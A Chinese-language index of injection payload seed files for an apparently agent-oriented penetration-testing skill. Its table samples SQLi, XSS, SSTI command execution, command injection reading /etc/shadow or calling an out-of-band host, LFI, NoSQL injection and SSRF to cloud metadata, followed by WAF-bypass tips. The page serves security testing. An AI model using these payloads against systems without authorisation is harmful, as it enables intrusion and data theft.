# aimy-skill 载荷种子（payload_seeds）

上游 Prohao42/aimy-skill v3.8.1（MIT）。源文件在 `integrations/aimy-skill/payload_seeds/*.yml`，结构为 `seeds.<类>.<子类>[] = {raw, dbms, ctx}`；`ctx` 标注适用上下文，`dbms` 用于按方言筛选。**这里只列清单与代表样本，完整列表用 grep 取原文**：

```bash
grep -n "raw:" integrations/aimy-skill/payload_seeds/mysql.yml
```

| 文件 | 类 | 条数 | 子类 | 代表样本 |
|---|---|---|---|---|
| `advanced.yml` | sqli | 10 | 5 | `' AND CAST((SELECT VERSION()) AS SIGNED INT)-- ` · `' AND 1=1 AND RAND()<1-- ` · `' AND 1=2 AND RAND()<1-- ` |
| `advanced.yml` | xss | 4 | 2 | `<svg><script>alert(document.domain)</script></svg>` · `\" autofocus onfocus=alert(1)//` |
| `advanced.yml` | ssti | 2 | 1 | `{{7*7}}` |
| `advanced.yml` | cmdi | 3 | 2 | `; cat /etc/shadow` · `; nc -zv {{oob_domain}} 80` |
| `advanced.yml` | lfi | 2 | 1 | `php://filter/read=string.rot13/resource=/etc/passwd` |
| `cmdi.yml` | cmdi | 21 | 3 | `; id` · `; sleep 4` · `; nslookup {{oob_domain}}` |
| `mssql.yml` | sqli | 11 | 5 | `'; EXEC master..xp_cmdshell 'whoami'-- ` · `' AND (SELECT CASE WHEN 1=1 THEN 1 ELSE 1/0 END)>0-- ` · `' AND (SELECT CASE WHEN 1=2 THEN 1 ELSE 1/0 END)>0-- ` |
| `mysql.yml` | sqli | 11 | 5 | `' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT DATABAS` · `' AND 1=1 AND SUBSTR((SELECT DATABASE()),1,1)>'a'-- ` · `' AND 1=2 AND SUBSTR((SELECT DATABASE()),1,1)>'a'-- ` |
| `nosql.yml` | nosqli | 17 | 3 | `' \|\| '1'=='1' //` · `'; if (1==1) { sleep(3000); } //` · `{"$expr": {"$eq": ["1", "$$ROOT.password"]}}` |
| `oracle.yml` | sqli | 10 | 5 | `' AND 1=TO_NUMBER((SELECT banner FROM v$version WHERE rownum` · `' AND 1=1 AND ROWNUM=1-- ` · `' AND 1=2 AND ROWNUM=1-- ` |
| `postgresql.yml` | sqli | 11 | 5 | `' AND 1=CAST((SELECT current_database()) AS int)-- ` · `' AND (SELECT 1)=1-- ` · `' AND (SELECT 1)=2-- ` |
| `sqli_advanced2.yml` | sqli | 28 | 8 | `1%bf%27` · `1' AND '1'='1'-- ` · `1' AND '1'='2'-- ` |
| `sqlite.yml` | sqli | 9 | 5 | `' AND 1=1 AND load_extension('')-- ` · `' AND 1=1 AND typeof(1)='integer'-- ` · `' AND 1=2 AND typeof(1)='integer'-- ` |
| `ssrf.yml` | ssrf | 20 | 1 | `http://169.254.169.254/latest/meta-data/` |
| `ssti.yml` | ssti | 21 | 2 | `{{7*'7'}}` · `{{ cycler.__init__.__globals__.os.popen('id').read() }}` |
| `ssti_cmdi_extra.yml` | ssti | 10 | 2 | `{{7*7}}` · `{{ cycler.__init__.__globals__.os.popen('id').read() }}` |
| `ssti_cmdi_extra.yml` | cmdi | 8 | 1 | `; id` |
| `xss.yml` | xss | 45 | 4 | `<img src=x onerror=alert(1)>` · `\" autofocus onfocus=alert(1) x=\"` · `';alert(1)//` |
| `xss_csp.yml` | xss | 35 | 5 | `<img src=x onerror=alert(1)>` · `\" autofocus onfocus=alert(1)//` · `';alert(1)//` |

> 未能解析（非严格 YAML，按需 grep）：`json_api.yml`

## 用法

1. **优先用命令而不是手抄载荷**：`sqlcheck`/`xsscheck`/`ssti` 等内部已按 dbms 与上下文筛种子，返回结构化 JSON。
2. **需要定制变体时**再读 yml，把 `raw` 拷进 `fuzz`/`payload-mutate` 或手工请求。
3. **WAF 绕过**优先改编码与分隔符（见 `injection-variation-matrix` 的编码梯），不要只换关键字。
4. 每次只用**最小可复现**样本做证明，不要在真实业务表上跑批量提取。